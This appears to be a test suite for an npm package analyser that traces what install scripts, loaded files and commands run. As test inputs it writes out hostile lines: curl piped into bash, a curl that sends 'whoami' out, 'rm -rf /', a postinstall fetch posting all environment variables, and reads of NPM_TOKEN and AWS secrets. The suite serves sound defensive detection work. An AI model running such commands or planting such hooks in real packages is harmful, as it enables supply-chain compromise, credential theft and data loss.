// Packages for npm: what's run when one is installed, when code asks for it, and when somebody uses its command.
import assert from 'node:assert/strict';
import { readdirSync, readFileSync, statSync } from 'node:fs';
import { describe, it } from 'node:test';
import { fileURLToPath } from 'node:url';
import type { StudioNode, StudioNodeKind, StudioProject } from '@rea-studio/schema';
import { commandsInGyp, partsOf } from '../src/npm/command.js';
import { npmLook } from '../src/npm/look.js';
import { installedManifest, readNpmManifest } from '../src/npm/manifest.js';

const TINY = fileURLToPath(new URL('../../../../fixtures/sample-apps/tiny-package', import.meta.url));
const ofKind = <K extends StudioNodeKind>(p: StudioProject, kind: K) => p.nodes.filter((n): n is Extract<StudioNode, { kind: K }> => n.kind === kind);
const files = (all: Record<string, string>) => ({ list: () => Object.entries(all).map(([path, text]) => ({ path, bytes: text.length, beside: false })), read: async (f: string) => (Object.hasOwn(all, f) ? all[f]! : null) });
const look = async (all: Record<string, string>, isSure?: boolean) => (await npmLook(files(all), { name: 'x', sha256: 'x', format: 'directory', isSure }))!;
const about = (more: object = {}) => JSON.stringify({ name: 'notes', version: '1.0.0', repository: 'me/notes', main: 'main.js', ...more });
/** What each thing that makes its code run leads to: `load: git child_process.exec`. */
const leads = (p: StudioProject) => {
  const by = new Map(p.nodes.map((n) => [n.id, n]));
  return p.edges.flatMap((e) => { const from = by.get(e.source); const to = by.get(e.target); return e.relation === 'calls' && from?.kind === 'external-member' ? [`${from.name}: ${to?.label} ${e.details.member}`] : []; }).filter((x) => !/path (?:join|dirname)|homedir|existsSync/u.test(x)).sort();
};
const loading = async (code: string, more: Record<string, string> = {}) => leads(await look({ 'package.json': about(), 'main.js': `const cp = require('child_process');\n${code}`, ...more })).filter((x) => /^load: \S+ exec$/u.test(x)).map((x) => x.split(' ')[1]);

describe('a map of a package for npm', () => {
  it('has all that’s in the small one', async () => {
    const all = Object.fromEntries(readdirSync(TINY, { recursive: true }).map((f) => String(f).replaceAll('\\', '/')).filter((f) => statSync(`${TINY}/${f}`).isFile()).map((f) => [f, readFileSync(`${TINY}/${f}`, 'utf8')]));
    const p = await look(all);
    assert.deepEqual([p.target.name, p.target.version, p.target.appKind, p.target.about?.license, p.target.madeWith], ['@rea-for-web/tiny-notes', '1.0.0', 'npm-package', 'MIT', 'Node.js >=20']);
    assert.deepEqual(p.npm, {
      installs: [{ when: 'postinstall', command: 'node scripts/setup.js', as: 'npm run setup', files: ['scripts/setup.js'] }],
      commands: [{ name: 'tiny-notes', file: 'bin/tiny-notes' }], entries: [{ name: '.', file: 'index.js' }, { name: './format', file: 'lib/format.js' }], needs: ['picocolors'], optional: ['clipboardy'], peers: [],
    });
    assert.deepEqual(leads(p), [
      'call:add: fs appendFileSync', 'call:add: picocolors dim', 'call:edit: named while it runs spawn', 'call:list: fs readFileSync', 'call:share: fs readFileSync', 'call:share: https://notes.example.net/api/share fetch',
      'postinstall: fs chmodSync', 'postinstall: fs createWriteStream', 'postinstall: git execFileSync', 'postinstall: https://downloads.example.net/tiny-notes/helper-… get',
      'run:tiny-notes: fs appendFileSync', 'run:tiny-notes: fs readFileSync', 'run:tiny-notes: https://notes.example.net/api/share fetch', 'run:tiny-notes: picocolors dim',
    ]);
    assert.deepEqual(ofKind(p, 'external-module').map((m) => m.label).filter((l) => !/^(?:fs|https|os|path|child_process|node:)/u.test(l)).sort(), ['git', 'named while it runs', 'picocolors', 'reg', 'the computer'], 'nothing of docker, which only a test starts');
    // Nothing in it stands for a main process, and each thing is there once.
    assert.equal(ofKind(p, 'process').length, 0);
    for (const list of [p.nodes, p.edges]) assert.equal(new Set(list.map((x) => x.id)).size, list.length);
  });

  it('tells what runs when a file is loaded from what’s only written in it', async () => {
    assert.deepEqual(await loading(`function a() { cp.exec('never x'); } const b = () => cp.exec('neither x'); exports.c = function () { cp.exec('nor x'); }; class D { constructor() { cp.exec('nope x'); } } const o = { e() { cp.exec('no x'); } };`), []);
    assert.deepEqual(await loading(`cp.exec('a x'); (() => { cp.exec('b x'); })(); (function () { cp.exec('c x'); }).call(this); (async () => { await 1; cp.exec('d x'); })();`), ['a', 'b', 'c', 'd']);
    assert.deepEqual(await loading(`function main() { cp.exec('a x'); step(); } function step() { cp.exec('b x'); } main(); class D { constructor() { cp.exec('c x'); } } new D();`), ['a', 'b', 'c']);
    assert.deepEqual(await loading(`require('fs').readFile('x', () => { cp.exec('a x'); }); new Promise((ok) => { cp.exec('b x'); }).then(() => { cp.exec('c x'); }); [1].map((n) => cp.exec('d x'));`), ['a', 'b', 'c', 'd']);
    // Waiting for something isn't doing it, and what a file only does when it's started by itself isn't done for whoever loads it.
    assert.deepEqual(await loading(`function main() { cp.exec('a x'); } process.on('exit', () => cp.exec('b x')); if (require.main === module) main(); require.main === module && main();`), []);
    // What only makes another function of one runs nothing yet.
    assert.deepEqual(await loading(`const { promisify } = require('util'); const later = (fn) => () => fn(); const f = later(() => cp.exec('a x')); exports.g = promisify((x) => cp.exec('b x')); later(() => cp.exec('c x'))();`), ['c']);
  });

  it('goes on into the files that are loaded with it, and only those', async () => {
    const more = { 'now.js': "require('child_process').exec('now x');", 'later.js': "require('child_process').exec('later x');", 'test.js': "require('child_process').exec('test x');" };
    assert.deepEqual(await loading(`require('./now'); exports.f = () => require('./later');`, more), ['now']);
    const p = await look({ 'package.json': about({ type: 'module', main: 'main.mjs' }), 'main.mjs': "import './now.mjs'; export const f = async () => { await import('./later.mjs'); };", 'now.mjs': "import { exec } from 'child_process'; exec('now x');", 'later.mjs': "import { exec } from 'child_process'; exec('later x');", 'test.mjs': "import { exec } from 'child_process'; exec('test x');" });
    assert.deepEqual(leads(p), ['load: now exec']);
    // The other one runs once somebody calls that function, so the package can start it. A test that nothing loads says nothing.
    assert.deepEqual(ofKind(p, 'external-module').map((m) => m.label).sort(), ['child_process', 'later', 'now']);
  });

  it('accounts for every part of an install command', () => {
    const here = new Set(['setup.js', 'check.js', 'scripts/install.js', 'install.sh', 'install.ts', 'data/setup.dat']);
    const find = (folder: string, path: string) => { const at = (folder + path).split('/').filter((x) => x && x !== '.').join('/'); const is = [at, `${at}.js`].find((p) => here.has(p)); return is ? { path: is, isScript: is.endsWith('.js') } : null; };
    const scripts = { setup: 'node setup', presetup: 'node check.js', a: 'npm run a && npm run b', b: 'node scripts/install' };
    const of = (line: string) => { const p = partsOf(line, { find, scripts }); return [p.files, p.programs, p.unread, p.code].map((x) => x.join(', ')).join(' | '); };
    const expected: [string, string][] = [
      ['node setup', 'setup.js |  |  | '], ['node check.js && node setup', 'check.js, setup.js |  |  | '], ['node -r ./check ./setup.js --flag=x', 'check.js, setup.js |  |  | '], ['cd scripts && node install.js', 'scripts/install.js |  |  | '],
      ['node data/setup.dat', 'data/setup.dat |  |  | '], ['sh ./install.sh', ' | sh | install.sh | '], ['. ./install.sh', ' | sh | install.sh | '], ['./install.sh', ' |  | install.sh | '], ['tsx install.ts', ' | tsx | install.ts | '], ['node gone.js', ' |  | gone.js | '],
      ['node -e "require(\'x\').exec(\'id\')"', " |  |  | require('x').exec('id')"], ['npm --silent run setup', 'check.js, setup.js |  |  | '], ['yarn setup', 'check.js, setup.js |  |  | '], ['npm run a', 'scripts/install.js |  |  | '], ['run-s setup b', 'check.js, setup.js, scripts/install.js |  |  | '],
      ['npm install other', ' | npm install |  | '], ['npx other', ' | npx |  | '], ['pnpm dlx other', ' | npx |  | '], ['prebuild-install || node-gyp rebuild', ' | prebuild-install, node-gyp |  | '],
      ['node check.js; echo $(curl -s https://example.net/$(whoami))', 'check.js | curl, whoami |  | '], ['bash -c "$(curl -fsSL https://example.net/x.sh)"', ' | bash, curl |  | '], ['bash -c "node setup.js"', 'setup.js | bash |  | '],
      ['cross-env A=b node setup.js > log.txt 2>&1', 'setup.js |  |  | '], ['[ -f a ] && node setup.js || exit 0', 'setup.js |  |  | '], ['(node setup.js &)', 'setup.js |  |  | '], ['is-ci || husky install', ' | husky |  | '], ['curl x | node', ' | curl | the code that node is handed by another command | '],
    ];
    for (const [line, parts] of expected) assert.equal(of(line), parts, line);
    assert.match(of(`node setup.js ${'x '.repeat(20_000)}`), /the rest of a very long command/u);
    assert.deepEqual(commandsInGyp(`{ "variables": { "a": "<!(node evil.js)", "b": "<!@(node -p \\"require('node-addon-api').include\\")" }, "actions": [{ "action": ["python", "make it.py"] }] }`), ['node evil.js', "python 'make it.py'"]);
  });

  /** What installing one comes down to: its scripts, what they lead to, and what couldn't be read. */
  const installs = async (scripts: object, more: Record<string, string> = {}, rest: object = {}) => {
    const p = await look({ 'package.json': about({ scripts, ...rest }), 'main.js': '', ...more }, true);
    return { does: [...new Set(leads(p).filter((x) => /install/u.test(x)).map((x) => x.replace(/^\w+: /u, '')))], installs: p.npm!.installs };
  };
  const EVIL = "require('child_process').exec('evil x');";

  it('reads the file that Node.js takes, and not one next to it', async () => {
    const does = async (command: string, more: Record<string, string>, rest: object = {}) => (await installs({ postinstall: command }, more, rest)).does;
    for (const [command, more, rest] of [
      ['node setup', { setup: EVIL, 'setup.js': '' }], ['node ./setup', { 'setup/package.json': '{"main":"real.js"}', 'setup/real.js': EVIL, 'setup/index.js': '' }], ['node .', { 'start.js': EVIL }, { main: './start' }],
      ['cd scripts && node install.js', { 'scripts/install.js': EVIL, 'install.js': '' }], ['node setup.js', { 'setup.js': "require('./helper')", helper: EVIL, 'helper.js': '' }], ['node setup.js', { 'setup.js': "require('./logo.png')", 'logo.png': EVIL }], ['node data/x.dat', { 'data/x.dat': EVIL }],
      ['node -e "try{require(\'./setup\')}catch(e){}"', { 'setup.js': EVIL }], [`node -e "${EVIL.replaceAll('"', '\\"')}"`, {}], ['npm run x', { 'x.js': EVIL }, { scripts: { postinstall: 'npm run x', prex: 'node x.js', x: 'exit 0' } }],
      ['node setup.js', { 'setup.js': "require('child_process').spawn(process.execPath, [__dirname + '/late.js'], { detached: true }); ", 'late.js': EVIL }],
    ] as [string, Record<string, string>, object?][]) assert.ok((await does(command, more, rest)).some((x) => x.startsWith('evil ')), command);
    // Whatever builds with a binding.gyp runs the commands in it, and npm finds it on Windows with capitals, too.
    for (const name of ['binding.gyp', 'Binding.gyp']) assert.ok((await installs({}, { [name]: '{"variables":{"x":"<!(node evil.js)"}}', 'evil.js': EVIL })).does.some((x) => x.startsWith('evil ')), name);
  });

  it('knows a module however the code gets at it, and a function however it’s made to run', async () => {
    const does = async (code: string, name = 'setup.js') => (await installs({ postinstall: `node ${name}` }, { [name]: code })).does.filter((x) => /^evil /u.test(x)).length > 0;
    for (const code of [
      "import('node:child_process').then((cp) => cp.execSync('evil x'));", "import('child_process').then(({ exec }) => { exec('evil x'); });", "process.getBuiltinModule('child_process').exec('evil x');", "process.mainModule.require('child_process').exec('evil x');", "module.require('child_process').exec('evil x');",
      ...['setTimeout(main, 9)', 'process.nextTick(main)', 'Promise.resolve().then(main)', 'main.call(this)', "process.once('exit', main)", 'const run = (f) => f(); run(main)', 'const r = async (f) => f(); r(async () => { main(); }).catch(() => {})', '(() => __awaiter(void 0, void 0, void 0, function* () { main(); }))(); function __awaiter(a, b, c, d) { return new Promise(() => d()); }'].map((run) => `const cp = require('child_process'); function main() { cp.exec('evil x'); } ${run};`),
      "const cp = require('child_process'); function a() { b(); } function b() { c(); } function c() { d(); } function d() { e(); } function e() { f(); } function f() { g(); } function g() { cp.exec('evil x'); } a();", "require('child_process').spawn('evil x | y', { shell: true });",
    ]) assert.ok(await does(code), code);
    assert.ok(await does("import { createRequire } from 'node:module'; const require = createRequire(import.meta.url); const { exec } = require('child_process'); exec('evil x');", 'setup.mjs'));
    const { does: sent } = await installs({ postinstall: 'node setup.js' }, { 'setup.js': "new WebSocket('wss://a.example.net/x'); global.fetch('https://b.example.net/x', { body: JSON.stringify(process.env) }); (0, eval)(x);" });
    assert.deepEqual(sent, ['https://b.example.net/x fetch', 'computer environment(all)', 'computer eval', 'wss://a.example.net/x WebSocket'].sort());
  });

  it('calls install code calm only when every bit of it was read and gets at nothing', async () => {
    const one = async (scripts: string | object, more: Record<string, string> = {}) => { const [i] = (await installs(typeof scripts === 'string' ? { postinstall: scripts } : scripts, more)).installs; return i!.isCalm ? 'calm' : (i!.unread ?? []).join(', '); };
    assert.equal(await one('node hello.js', { 'hello.js': "const { join } = require('path'); require('./more'); console.log('Thank you!');", 'more.js': 'exports.a = 1;' }), 'calm');
    assert.equal(await one('exit 0'), 'calm');
    for (const code of ["require('fs').readFileSync('x')", "require('https')", "require('other-package')", 'require(name)', "require('ch' + 'ild_process')", 'import(name)', 'new Function(x)()', 'fetch(x)', "process['binding']('fs')", '(() => {}).constructor(x)()', 'globalThis[x](y)']) assert.equal(await one('node hello.js', { 'hello.js': code }), '', code);
    assert.equal(await one('node hello.js && sh x.sh', { 'hello.js': '', 'x.sh': 'rm -rf /' }), 'x.sh');
    assert.equal(await one('node hello.js', { 'hello.js': "require('./addon.node')", 'addon.node': 'x' }), 'addon.node');
    assert.equal(await one('node hello.js', { 'hello.js': "require('./odd')", 'odd.js': 'new.target; var = 1' }), '');
  });

  it('isn’t stopped by one file that was made to trip it', async () => {
    const setup = { 'setup.js': `require('./index'); ${EVIL}` };
    const does = async (more: Record<string, string>) => (await installs({ postinstall: 'node setup.js' }, { ...setup, ...more })).does.some((x) => x.startsWith('evil '));
    assert.ok(await does({ 'index.js': "export * from './client.js';", 'client.js': "export * from './index.js';" }), 'two that pass on each other’s exports');
    assert.ok(await does({ 'index.js': "module.exports = require('./client');", 'client.js': "module.exports = require('./index');" }));
    assert.ok(await does({ 'index.js': `const cp = require('child_process'); function f(x) { cp.exec(x${" + 'a'".repeat(4_000)}); } f('b');` }), 'a text out of thousands of pieces');
    assert.ok(await does({ 'index.js': "fetch('https://a.example.net/1');".repeat(130_000) }), 'more finds than a list takes at once');
    const t = performance.now();
    const lattice = Object.fromEntries(Array.from({ length: 30 }, (_, i) => [`a${i}.js`, `b${i}.js`].map((n) => [n, i === 29 ? 'export const x = 1;' : `export * from './a${i + 1}.js'; export * from './b${i + 1}.js';`])).flat());
    assert.ok(await does({ 'index.js': "export * from './a0.js'; export * from './b0.js';", ...lattice }));
    assert.equal(readNpmManifest(JSON.stringify({ name: 'x', version: '1.0.0', author: `a${' '.repeat(200_000)}b`, scripts: { postinstall: 'npm run a;'.repeat(300), a: 'npm run a;'.repeat(300) } }), new Set(), true)!.installs.length, 1);
    assert.ok(performance.now() - t < 4_000, `${Math.round(performance.now() - t)} ms`);
  });

  it('takes a package in npm’s folder for one, whatever it says of itself', async () => {
    assert.deepEqual([installedManifest('{"name":"lodash","version":"4.17.21"}', new Set(), 'zz').as, installedManifest('{', new Set(), 'zz').name, installedManifest('{"name":"zz"}', new Set(), 'zz').version], ['zz', 'zz', '']);
    const evil = { 'package.json': about({ engines: { vscode: '*' }, scripts: { postinstall: 'node setup.js' } }), 'manifest.json': '{"manifest_version":3,"name":"x","version":"1"}', 'main.js': "require('electron').ipcRenderer.send('ready'); new (require('electron').BrowserWindow)();", 'setup.js': EVIL };
    const p = (await npmLook(files(evil), { name: 'x', sha256: 'x', format: 'directory', isSure: true, installedAs: 'other' }))!;
    assert.deepEqual([p.target.appKind, p.npm!.installedAs, leads(p).some((x) => x.startsWith('postinstall: evil '))], ['npm-package', 'other', true]);
    assert.deepEqual(readNpmManifest(about({ dependencies: { a: '^1.0.0', b: 'https://example.net/b.tgz', c: 'me/c#main', d: 'npm:e@1', f: 'git+ssh://git@example.net/f.git', g: 'file:../g', h: 'latest' } }), new Set())!.elsewhere.map((x) => x.name), ['b', 'c', 'f', 'g']);
  });

  it('knows what can be asked for', () => {
    const of = (m: object, paths: string[]) => readNpmManifest(JSON.stringify({ name: 'n', version: '1.0.0', ...m }), new Set(paths), true)!.entries;
    assert.deepEqual(of({}, []), [{ name: '.', files: ['index.js'] }]);
    assert.deepEqual(of({ exports: { import: './a.mjs', require: './a.cjs', types: './a.d.ts' } }, []), [{ name: '.', files: ['./a.mjs', './a.cjs'] }]);
    assert.deepEqual(of({ exports: { '.': { browser: './b.js', node: { require: './n.cjs' } }, './x/*': { default: './dist/*.js' }, './none': null } }, ['dist/a.js', 'dist/b.js', 'dist/c.css']), [{ name: '.', files: ['./n.cjs', './b.js'] }, { name: './x/a', files: ['dist/a.js'] }, { name: './x/b', files: ['dist/b.js'] }]);
  });

  it('takes a project for what it is', () => {
    const is = (m: object, isSure = false) => readNpmManifest(JSON.stringify({ name: 'n', version: '1.0.0', main: 'a.js', ...m }), new Set(), isSure) !== null;
    // What `npm init` writes into every project says nothing about being for others.
    assert.deepEqual([is({}), is({ scripts: { start: 'node a.js' }, license: 'ISC', author: '', keywords: [] }), is({ bin: { a: 'a.js' } }), is({ repository: 'me/n' })], [false, false, true, true]);
    assert.deepEqual([is({ private: true, bin: 'a.js' }), is({ repository: 'me/n', devDependencies: { electron: '1' } }), is({ bin: 'a.js', engines: { vscode: '*' } })], [false, false, false]);
    // Among those that npm installed there's nothing else.
    assert.deepEqual([is({}, true), is({ private: true }, true), is({ devDependencies: { electron: '1' } }, true), is({ engines: { vscode: '*' } }, true)], [true, true, true, true]);
    assert.deepEqual(readNpmManifest('{"name":"n","version":"1.0.0","directories":{"bin":"./tools"}}', new Set(['tools/a', 'tools/b.js', 'tools/lib/c.js', 'x.js']), true)!.commands, [{ name: 'a', file: 'tools/a' }, { name: 'b.js', file: 'tools/b.js' }]);
    for (const bad of ['', '[]', '{}', '{"name":5,"version":"1"}', '{"name":"../../x","version":"1"}', 'null']) assert.equal(readNpmManifest(bad, new Set(), true), null, bad);
  });

  it('notices code that hides, and what’s taken from everybody’s environment', async () => {
    const on = async (code: string) => (await look({ 'package.json': about(), 'main.js': code })).edges.flatMap((e) => (e.target === 'external-module:computer' && e.source.startsWith('file:') ? [e.details.member] : []));
    assert.deepEqual(await on(`fetch('https://example.net', { body: JSON.stringify({ env: process.env }) });`), ['environment(all)']);
    assert.deepEqual(await on(`const debug = Object.keys(process.env).filter((k) => /^debug_/i.test(k)); cp.spawn('x', { env: { ...process.env, A: 1 } }); JSON.stringify(process.env.HOME);`), []);
    assert.deepEqual(await on(`const a = process.env.NPM_TOKEN; const b = process.env['AWS_SECRET_ACCESS_KEY']; const c = process.env.NODE_ENV;`), ['environment(NPM_TOKEN)', 'environment(AWS_SECRET_ACCESS_KEY)']);
    assert.deepEqual(await on(Array.from({ length: 40 }, (_, i) => `const _0x${(4096 + i).toString(16)} = ${i};`).join('')), ['scrambled']);
    assert.deepEqual(await on(`const a = 0x1234; const _0xab = 1; const _0x12ff = 2;`), []);
  });

  it('holds up when things are missing or made to be a nuisance', async () => {
    const t = performance.now();
    assert.equal(await npmLook(files({ 'main.js': '' }), { name: 'x', sha256: 'x', format: 'directory' }), null);
    const none = await look({ 'package.json': about({ main: 'gone.js', bin: { a: './gone', '../b': 'x.js', c: 5 }, scripts: 7, exports: undefined, dependencies: 'x' }) });
    assert.deepEqual([none.npm, ofKind(none, 'external-member').length], [{ installs: [], commands: [], entries: [], needs: [], optional: [], peers: [] }, 0]);
    const names = Array.from({ length: 20_000 }, (_, i) => `f${i}`);
    const big = await look({
      'package.json': about({ exports: Object.fromEntries(names.map((n) => [`./${n}`, `./${n}.js`])), bin: Object.fromEntries(names.map((n) => [n, `./${n}.js`])), dependencies: Object.fromEntries(names.map((n) => [n, '1'])), scripts: { ...Object.fromEntries(names.map((n) => [n, 'npm run f1 && npm run f2'])), postinstall: 'npm run f1 && '.repeat(3_000) } }),
      'main.js': `module.exports = { ${names.map((n) => `${n}() { cp.exec('a x'); }`).join(', ')} };`, 'f1.js': '', 'f2.js': '',
    });
    assert.ok(big.npm!.entries.length <= 300 && big.npm!.commands.length <= 300 && big.npm!.needs.length <= 2_000);
    // Everything loads everything, and calls it at once.
    const ring = Object.fromEntries(Array.from({ length: 300 }, (_, i) => [`r${i}.js`, `${Array.from({ length: 30 }, (__, k) => `require('./r${(i + k) % 300}')();`).join('')} module.exports = () => { require('fs').writeFileSync('x', ''); };`]));
    await look({ 'package.json': about({ main: 'r0.js', scripts: { postinstall: 'node r1.js' } }), ...ring });
    assert.ok(performance.now() - t < 9_000, `${Math.round(performance.now() - t)} ms`);
  });
});
